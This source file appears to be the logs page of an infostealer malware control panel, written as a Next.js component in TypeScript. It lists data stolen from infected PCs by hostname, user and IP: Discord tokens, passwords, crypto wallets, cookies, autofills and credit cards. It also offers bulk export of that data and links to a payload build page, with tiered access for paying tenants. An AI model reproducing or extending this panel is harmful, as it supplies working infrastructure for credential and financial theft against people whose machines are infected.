import Link from "next/link";
import {
  ArrowDown, Cookie, MessageSquare, CreditCard, Download, FileSearch, FormInput, Hammer, KeyRound, LayoutGrid, RefreshCw,
  ScrollText, Search, Wallet,
} from "lucide-react";
import { requireUser } from "@/lib/auth-helpers";
import { db } from "@/lib/db";
import { Badge } from "@/components/ui/badge";
import { Button } from "@/components/ui/button";
import { EmptyState } from "@/components/ui/empty-state";
import { LogsTable, type LogRow } from "@/components/logs/logs-table";
import { GroupedTable, ExportButton } from "@/components/logs/grouped-table";
import { isMasked, fakeCookies, canManage } from "@/lib/visibility";
import { cn } from "@/lib/utils";
import { dataOwnerId } from "@/lib/operator";
import { Lock } from "lucide-react";

export const metadata = { title: "Session Logs" };
export const dynamic = "force-dynamic";

const TABS = [
  { key: "hits", label: "Hits", icon: LayoutGrid },
  { key: "discord", label: "Discord Tokens", icon: MessageSquare },
  { key: "passwords", label: "Passwords", icon: KeyRound },
  { key: "wallets", label: "Wallets", icon: Wallet },
  { key: "cookies", label: "Cookies", icon: Cookie },
  { key: "autofills", label: "Autofills", icon: FormInput },
  { key: "creditcards", label: "Credit Cards", icon: CreditCard },
  { key: "keywords", label: "Keywords", icon: ScrollText },
] as const;

const TAB_UNIT: Record<string, string> = {
  cookies: "COOKIE FILES",
  passwords: "PASSWORDS",
  discord: "TOKENS",
  wallets: "WALLETS",
  autofills: "AUTOFILLS",
  creditcards: "CARDS",
  keywords: "KEYWORDS",
};

const PAGE_SIZE = 20;
type Params = Promise<{ tab?: string; q?: string; time?: string; page?: string }>;

/** Agents resend profiles every cycle — collapse to the newest row per cookie/login/card. */
function dedupeRows(rows: LogRow[]): LogRow[] {
  const seen = new Set<string>();
  return rows.filter((row) => {
    const d = row.data as Record<string, unknown>;
    const key = [d.domain, d.name, d.url, d.field, d.number, d.value].join("|").toLowerCase();
    if (seen.has(key)) return false;
    seen.add(key);
    return true;
  });
}

export default async function LogsPage({ searchParams }: { searchParams: Params }) {
  const user = await requireUser();
  const params = await searchParams;
  const masked = isMasked(user);
  const ownerId = await dataOwnerId();
  const tab = masked
    ? "cookies"
    : TABS.some((t) => t.key === params.tab)
      ? params.tab!
      : "hits";
  const q = (params.q ?? "").trim().slice(0, 100);
  const time = ["today", "week", "all"].includes(params.time ?? "") ? params.time! : "all";
  const requestedPage = Math.max(1, Number.parseInt(params.page ?? "1", 10) || 1);
  const pageSize = masked ? 5 : PAGE_SIZE;

  const timeFilter =
    time === "today"
      ? new Date(new Date().setHours(0, 0, 0, 0))
      : time === "week"
        ? new Date(Date.now() - 7 * 86400000)
        : undefined;

  const where = {
    ownerId,
    category: tab,
    ...(timeFilter ? { createdAt: { gte: timeFilter } } : {}),
    ...(q
      ? {
          OR: [
            { session: { hostname: { contains: q, mode: "insensitive" as const } } },
            { session: { user: { contains: q, mode: "insensitive" as const } } },
            { session: { ip: { contains: q, mode: "insensitive" as const } } },
          ],
        }
      : {}),
  };

  const sessionWhere = {
    ownerId,
    ...(timeFilter ? { lastSeen: { gte: timeFilter } } : {}),
    ...(q
      ? {
          OR: [
            { hostname: { contains: q, mode: "insensitive" as const } },
            { user: { contains: q, mode: "insensitive" as const } },
            { ip: { contains: q, mode: "insensitive" as const } },
          ],
        }
      : {}),
  };

  const [grouped, total, rawRows, hitSessions] = await Promise.all([
    db.logEntry.groupBy({ by: ["category"], where: { ownerId }, _count: { _all: true } }),
    tab === "hits" && !masked ? db.session.count({ where: sessionWhere }) : db.logEntry.count({ where }),
    db.logEntry.findMany({
      where,
      orderBy: { createdAt: "desc" },
      skip: 0,
      take: tab === "hits" && !masked ? 0 : 12000,
      include: {
        session: {
          select: {
            id: true, hostname: true, user: true, ip: true, os: true, browser: true,
            version: true, stubId: true,
          },
        },
      },
    }),
    // Hits are aggregated per machine: one row per PC, not one per report cycle.
    tab === "hits" && !masked
      ? db.session.findMany({
          where: sessionWhere,
          orderBy: { lastSeen: "desc" },
          skip: (requestedPage - 1) * pageSize,
          take: pageSize,
          select: {
            id: true, hostname: true, user: true, ip: true, os: true, browser: true,
            version: true, stubId: true, lastSeen: true,
          },
        })
      : Promise.resolve([]),
  ]);

  const counts = new Map(grouped.map((g) => [g.category, g._count._all]));

  const sessionIds = [...new Set([...rawRows.map((r) => r.sessionId), ...hitSessions.map((s) => s.id)])];
  const related = sessionIds.length
    ? await db.logEntry.groupBy({
        by: ["sessionId", "category"],
        where: { ownerId, sessionId: { in: sessionIds }, category: { in: ["wallets", "hits"] } },
        _count: { _all: true },
      })
    : [];
  const wallets = new Map(related.filter((r) => r.category === "wallets").map((r) => [r.sessionId, r._count._all]));
  const apps = new Map(related.filter((r) => r.category === "hits").map((r) => [r.sessionId, r._count._all]));

  // Grouped view: one row per PC with how many files it has for the active tab.
  const perSession = new Map<string, { count: number; preview: string; lastAt: Date }>();
  for (const r of rawRows) {
    const d = r.data as Record<string, unknown>;
    const preview = String(d.domain ?? d.url ?? d.website ?? d.name ?? d.field ?? d.login ?? d.value ?? "").slice(0, 60);
    const cur = perSession.get(r.sessionId);
    if (cur) cur.count += 1;
    else perSession.set(r.sessionId, { count: 1, preview, lastAt: r.createdAt });
  }
  const groupedRows = [...perSession.entries()]
    .map(([sessionId, info]) => {
      const s = rawRows.find((r) => r.sessionId === sessionId)!.session;
      return {
        sessionId,
        hostname: s.hostname,
        user: s.user,
        ip: s.ip,
        count: info.count,
        preview: info.preview,
        lastAt: info.lastAt.toISOString(),
      };
    })
    .sort((a, b) => b.lastAt.localeCompare(a.lastAt));
  const totalCaptures = groupedRows.reduce((sum, r) => sum + r.count, 0);
  // Compact recent account chips for the toolbar (Bombay lists the owners right in the filter bar).
  const ownerChips = [...new Map(rawRows.map((r) => [r.sessionId, { id: r.sessionId, name: r.session.user || r.session.hostname }])).values()].slice(0, 12);
  const totalPages = Math.max(1, Math.ceil((tab === "hits" ? total : groupedRows.length || total) / pageSize));
  const page = Math.min(requestedPage, totalPages);

  const rows: LogRow[] = rawRows.map((r) => ({
    id: r.id,
    category: r.category,
    module: r.module,
    createdAt: r.createdAt.toISOString(),
    data: r.data as Record<string, unknown>,
    session: r.session,
    wallets: wallets.get(r.sessionId) ?? 0,
    apps: apps.get(r.sessionId) ?? 0,
  }));

  // One synthetic "hit" row per machine — the PC itself, with its latest contact time.
  const hitRows: LogRow[] = hitSessions.map((s) => ({
    id: `pc-${s.id}`,
    category: "hits",
    module: "system.info",
    createdAt: s.lastSeen.toISOString(),
    data: { hostname: s.hostname, user: s.user, ip: s.ip, os: s.os },
    session: s,
    wallets: wallets.get(s.id) ?? 0,
    apps: apps.get(s.id) ?? 0,
  }));

  // Masked tenants see only the five newest real cookies, never the archive.
  const unique = dedupeRows(rows);
  const displayRows: LogRow[] =
    masked && tab === "cookies" && unique.length === 0
      ? fakeCookies(user.id).slice(0, 5).map((c, i) => ({
          id: `preview-${i}`,
          category: "cookies",
          module: "browser.cookies",
          createdAt: new Date(Date.now() - i * 3600000).toISOString(),
          data: c as unknown as Record<string, unknown>,
          session: {
            id: "preview", hostname: "PENDING", user: "—", ip: "—",
            os: "—", browser: c.browser, version: "—", stubId: null,
          },
          wallets: 0,
          apps: 0,
        }))
      : masked && tab === "cookies"
        ? unique.slice(0, 5)
        : tab === "hits" && !masked
          ? hitRows
          : unique;

  function href(patch: Record<string, string | number | undefined>) {
    const sp = new URLSearchParams();
    const next = { tab, q, time, page: undefined as number | undefined, ...patch };
    if (next.tab) sp.set("tab", String(next.tab));
    if (next.q) sp.set("q", String(next.q));
    if (next.time && next.time !== "all") sp.set("time", String(next.time));
    if (next.page && next.page > 1) sp.set("page", String(next.page));
    const qs = sp.toString();
    return `/logs${qs ? `?${qs}` : ""}`;
  }

  return (
    <div className="mx-auto max-w-[1500px]">
      <div className="mb-3 flex flex-wrap items-center justify-between gap-2">
        <p className="text-[11.5px] text-muted">
          {masked
            ? "Deine 5 neuesten Cookies pro Client."
            : `${total.toLocaleString("en-US")} Sessions · ${counts.get("cookies") ?? 0} Cookies gesamt`}
        </p>
        <div className="flex items-center gap-1">
          <Button asChild variant="ghost" size="icon-sm" title="Archiv herunterladen">
            <a href={`/api/export/all${q ? `?q=${encodeURIComponent(q)}` : ""}`}>
              <Download />
            </a>
          </Button>
          <Button asChild variant="ghost" size="icon-sm" title="Cookie-Jar">
            <a href="/api/cookies/export">
              <Cookie />
            </a>
          </Button>
          <Button asChild variant="ghost" size="icon-sm" title="CSV">
            <a href={`/api/logs/export?tab=${tab}&format=csv${q ? `&q=${encodeURIComponent(q)}` : ""}${time !== "all" ? `&time=${time}` : ""}`}>
              <span className="font-mono text-[9px] font-bold">CSV</span>
            </a>
          </Button>
          <Button asChild variant="ghost" size="icon-sm" title="Build">
            <Link href="/build">
              <Hammer />
            </Link>
          </Button>
        </div>
      </div>

      <div
        className="-mx-1 flex items-center gap-1 overflow-x-auto px-1 pb-2 scrollbar-none sm:mx-0 sm:flex-wrap sm:gap-1.5 sm:overflow-visible sm:px-0"
        role="tablist"
        aria-label="Log categories"
      >
        {TABS.map((t) => {
          const active = tab === t.key;
          const locked = masked && t.key !== "cookies";
          return (
            <Link
              key={t.key}
              role="tab"
              aria-selected={active}
              href={href({ tab: t.key, page: undefined })}
              className={cn(
                "flex h-9 shrink-0 items-center gap-2 rounded-[7px] border px-3 text-[12px] font-semibold transition-colors",
                active
                  ? "border-white/15 bg-white/[0.08] text-ink"
                  : "border-transparent text-muted hover:bg-white/[0.04] hover:text-ink",
                locked && "opacity-60",
              )}
            >
              <t.icon className="size-3.5 text-faint" />
              {t.label}
              <span className="rounded-[4px] bg-white/[0.07] px-1.5 py-0.5 font-mono text-[10px] font-semibold text-muted">
                {locked ? <Lock className="size-2.5" /> : (counts.get(t.key) ?? 0)}
              </span>
            </Link>
          );
        })}
      </div>

      <div className="rounded-[10px] border border-border bg-[#0A0A0A] p-2.5">
        <form className="flex flex-wrap items-center gap-2" action="/logs">
          <input type="hidden" name="tab" value={tab} />
          <div className="relative min-w-[180px] flex-1">
            <Search className="pointer-events-none absolute left-3 top-1/2 size-3.5 -translate-y-1/2 text-faint" />
            <input
              name="q"
              defaultValue={q}
              placeholder="Search PC, user, IP"
              className="h-9 w-full rounded-input border border-border bg-black pl-9 pr-3 text-[12px] outline-none focus:border-[#3a3a3a]"
              aria-label="Search logs"
            />
          </div>
          <div className="flex items-center gap-1">
            {[["today", "Today"], ["week", "Week"], ["all", "All"]].map(([v, l]) => (
              <Link
                key={v}
                href={href({ time: v, page: undefined })}
                className={cn(
                  "flex h-9 items-center gap-1 rounded-[6px] border px-2.5 text-[11.5px] font-medium",
                  time === v ? "border-white/15 bg-white/[0.07] text-ink" : "border-border text-muted hover:text-ink",
                )}
              >
                <ArrowDown className="size-3" /> {l}
              </Link>
            ))}
          </div>
        </form>
      </div>

      <div className="mt-3 overflow-hidden rounded-card border border-border bg-card">
        <div className="flex items-center justify-between gap-2 border-b border-border px-3 py-2 text-[10px] text-muted">
          <span className="flex min-w-0 items-center gap-2 truncate">
            <span className="size-1.5 shrink-0 rounded-full bg-white" />
            <span className="truncate">{(masked ? displayRows.length : total).toLocaleString("en-US")} results</span>
            {masked ? <Badge variant="emerald">newest 5</Badge> : null}
          </span>
          <span className="flex shrink-0 items-center gap-1 text-faint">
            <Button asChild variant="ghost" size="icon-sm" title="Refresh">
              <a href={href({})}>
                <RefreshCw />
              </a>
            </Button>
            {masked
              ? "newest 5 of " + total.toLocaleString("en-US")
              : "Page " + page + " of " + totalPages}
          </span>
        </div>

        {displayRows.length === 0 && (tab === "hits" ? hitSessions.length === 0 : groupedRows.length === 0) ? (
          <EmptyState
            icon={FileSearch}
            title="No logs to show."
            description="Create a build, run it on a test PC, then refresh — or adjust your filters."
            action="Build"
            href="/build"
          />
        ) : tab === "hits" && !masked ? (
          <GroupedTable
            unit="APPS"
            rows={hitSessions.map((s) => ({
              sessionId: s.id,
              hostname: s.hostname,
              user: s.user,
              ip: s.ip,
              count: apps.get(s.id) ?? 0,
              preview: [s.os, s.browser, s.version].filter(Boolean).join(" · "),
              lastAt: s.lastSeen.toISOString(),
            }))}
          />
        ) : (
          <>
            <div className="flex flex-wrap items-center justify-between gap-2 border-b border-border px-5 py-3 text-[11.5px] text-muted">
              <span>{totalCaptures.toLocaleString("en-US")} {TAB_UNIT[tab] ?? "files"} across {groupedRows.length.toLocaleString("en-US")} logs</span>
              <span className="flex items-center gap-2">
                <span className="hidden font-mono text-[10px] text-faint md:inline">page {page}/{totalPages}</span>
                <ExportButton
                  href={tab === "cookies" ? "/api/cookies/export" : `/api/logs/export?tab=${tab}&format=csv${q ? `&q=${encodeURIComponent(q)}` : ""}${time !== "all" ? `&time=${time}` : ""}`}
                  label={tab === "cookies" ? "Export All" : "Export CSV"}
                />
              </span>
            </div>
            <GroupedTable
              unit={TAB_UNIT[tab] ?? "FILES"}
              rows={groupedRows.slice((page - 1) * pageSize, page * pageSize)}
            />
          </>
        )}

        {!masked && totalPages > 1 ? (
          <div className="flex items-center justify-end gap-1 border-t border-border px-4 py-2">
            <Button asChild variant="secondary" size="sm" className={cn(page <= 1 && "pointer-events-none opacity-40")}>
              <Link href={href({ page: page - 1 })}>Previous</Link>
            </Button>
            <Button asChild variant="secondary" size="sm" className={cn(page >= totalPages && "pointer-events-none opacity-40")}>
              <Link href={href({ page: page + 1 })}>Next</Link>
            </Button>
          </div>
        ) : null}
      </div>
    </div>
  );
}

